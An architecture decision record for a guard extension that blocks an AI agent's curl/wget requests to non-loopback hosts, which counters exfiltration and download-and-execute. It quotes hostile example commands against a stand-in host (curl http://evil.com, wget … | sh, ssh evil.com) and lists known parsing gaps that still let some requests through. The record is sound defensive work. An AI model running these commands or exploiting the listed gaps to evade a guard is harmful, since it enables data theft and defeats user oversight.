# ADR 0015: Network guard blocks curl/wget requests to non-loopback hosts

- Status: accepted
- Date: 2026-11-25
- Author: Giuseppe Trisciuoglio
- Issues: [#65](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/65), [#167](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/167), [#179](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/179), [#197](https://github.com/giuseppe-trisciuoglio/pi-prevent-destructive-commands/issues/197)

## Context

The extension confined file access to the workdir ([ADR 0002](0002-workdir-guard.md))
but let the agent run `curl`/`wget` against any host. That is a channel to
exfiltrate project data or to download and execute untrusted content
(`wget -qO- … | sh`) without the user's consent. The only HTTP client rule
([ADR 0009](0009-effect-based-remote-deletion.md)) covered destructive GitHub
API requests.

Authorization had to follow the existing per-project model (`/git-guards`,
`/workdir-guard`): a flag in the user-managed
`.pi/prevent-destructive-commands.json` that the agent cannot write.

## Decision

`src/rules/network-guard.ts` inspects every `curl` and `wget` invocation in
command position (at the start of a command or after wrappers such as `sudo`,
`env`, `timeout`, `command`, `exec`) and is invoked from `checkTokens`, so it
also covers `bash -c`, `xargs`, `find -exec` and heredoc-executed scripts.

The shell keywords `if`, `then`, `elif`, `else`, `while`, `until`, `do`, `{` and
`!` also introduce a command when the keyword itself is in command position.
The network guard reuses `SHELL_COMMAND_KEYWORDS` from `src/cwd-tracking.ts`
and recursively checks the keyword's position. This covers conditions, loop
bodies, groups, negation and function bodies on one line or several without
treating keyword-shaped arguments as commands: `echo do curl http://evil.com`
stays allowed. The change only adds blocks; loopback and disabled-guard
behavior is unchanged.

Three further shell constructs introduce a command position without being
keywords, wrappers or operators, and are handled in the same backward walk:

- `function <name> {`: the `{` opens a body whose commands are found;
  `f() { … }` was already covered through its parentheses. The name after
  `function` is not a command, so a function named like a client
  (`function curl { echo hi; }`, with or without parentheses, on one line or
  several) stays allowed, while a request inside its body is blocked.
- `coproc`, with or without a name (`coproc curl …`, `coproc NAME curl …`,
  `coproc NAME { curl …; }`): the keyword runs or names the command that
  follows. A word between `coproc` and `{` is the NAME and stays allowed
  (`coproc curl { echo hi; }`), a request inside the body stays blocked.
- `builtin`: it runs the following command directly, alone or stacked with
  `command`.

A redirection written before the command does not end the search for the
command position: the walk skips the redirect operator and its whole target
word, in every written form the tokenizer splits into separate tokens — `>o`, `>|o`,
`>&o`, `{fd}>o`, `<>f`, `<&3`, `2>&1`, `&>o`, `&>>o` — so `>o curl
http://evil.com` and `if 2>&1 curl http://evil.com; then ls; fi` are blocked,
also behind a pipe or a background separator (`a | >o curl http://evil.com`,
`cmd & >o curl http://evil.com`), while the same forms written after the
operands leave the client word an argument of the earlier command (`echo hi
>|o curl http://evil.com` stays allowed, like `cmd &>o curl http://evil.com`
where `&>o` belongs to `cmd`). A client word that is itself a redirect target
stays out of the guard (`grep x > curl http.txt` is not a request). Words
shaped like the constructs keep their meaning as arguments (`echo coproc curl
http://evil.com` stays allowed, because the walk still reaches the ordinary
word `echo`).

The target word is read from the command source with its quotes, escapes,
`$(…)`, `${…}`, backticks and process substitutions, so a target split into
several tokens is skipped as one (`> out-"$i".json curl …`, `> logs/$(date
+%F).log 2>&1 curl …`). A quoted or escaped `>`, `<`, `|` or `&` is not treated
as part of a redirection, and `>|` or `>&` count as one operator only when the
two characters are adjacent: in `cat a | grep ">" | ssh evil.com` the pipe
still separates the commands.

Known limits:

- Blocked although nothing is requested: `>/dev/null command -v curl wget`,
  `2>/dev/null command -v curl wget`, `builtin command -v curl wget` (plain
  `command -v curl wget` is already blocked), and `coproc grep curl x.com` or
  `coproc tail -f curl x.com`, because the word after `coproc` is read as a
  possible NAME.
- Allowed: `sudo -u function curl http://evil.com` (a user named `function`)
  and `X="a b" 2>&1 curl http://evil.com`.
- Arguments after a `2>&1` that follows the client are not read
  (`curl 2>&1 http://evil.com`). Because `2>&1` is no longer read as a
  separator before a client word, `curl 2>&1 curl http://evil.com` is allowed
  too.

- **Only loopback is trusted**: `localhost`, `*.localhost`, `127.0.0.0/8`,
  `::1`, IPv4-mapped `::ffff:127.x.x.x` and `0.0.0.0`. Private networks,
  link-local (including `169.254.169.254` cloud metadata), unique-local IPv6,
  mDNS `*.local` and single-label names are external: a LAN is not a trust
  boundary the agent should cross without consent.
- **Targets** are positional URLs (with or without scheme), `--url`, proxy
  options (`-x`/`--proxy`, `--preproxy`, `--proxy1.0`, `--socks*`), the
  destination of `--connect-to`, the addresses of `--resolve`, `--doh-url`
  and wget `-B`/`--base`. Option values are skipped using per-client tables of
  value-taking options, so `-H "Host: example.com"` is not a target. For curl
  the table also drives short clusters, which end at the first value-taking
  letter, and `X`/`--request` takes a value: the method of
  `curl -X POST http://localhost:3000` (alone or at the end of a cluster,
  `-sX POST`) is consumed as its option value and is not read as a host, while
  a request to an external host stays blocked with any method. Shell
  output redirection operators and their destinations are removed before target
  parsing, so `2>/dev/null`, `1> out.txt` and `2>&1` cannot become phantom hosts.
  The workdir guard still validates redirection destinations independently.
- **Hosts are normalized** through the WHATWG URL parser (`http://<host>`), so
  decimal/hex IPv4 forms (`2130706433`, `0x7f.1`), case and trailing dots do
  not bypass the loopback check. `userinfo@` is stripped
  (`http://localhost@example.com` targets `example.com`).
- **Unknowable targets are blocked**: values with `$`, backticks, `{{…}}`
  (curl variables), globbing characters in the host, and target lists read
  from files (`wget -i`, `curl -K`/`--config`, `curl --url @file`).
- `file://` URLs are ignored (the workdir guard owns file access).
- **Authorization**: `disableNetworkGuard` in the project config (default
  `false`), toggled with `/network-guard [on|off|status]`
  (`src/network-guard-command.ts`). `CheckerOptions.networkGuardEnabled`
  carries the flag; omitted means enabled.
- The GitHub API destructive-request check runs independently and stays
  active when the network guard is disabled.

## Consequences

- With the default config, `curl`/`wget` work only against local services;
  any other request asks the user to run `/network-guard off`.
- Classification is static: no DNS lookup, so a public name that resolves to
  `127.0.0.1` is still blocked, and a hostile name cannot be laundered through
  a local resolver.
- Unknown long options that take a value may make the guard read their value
  as a URL and block conservatively.
- Other network clients (HTTPie/xh, `nc`, `ssh`, `git`, package managers,
  inline interpreters) and proxies configured through environment variables or
  `.curlrc`/`.wgetrc` are out of scope.
- Existing GitHub API tests run with the network guard disabled to keep
  asserting the independent check.
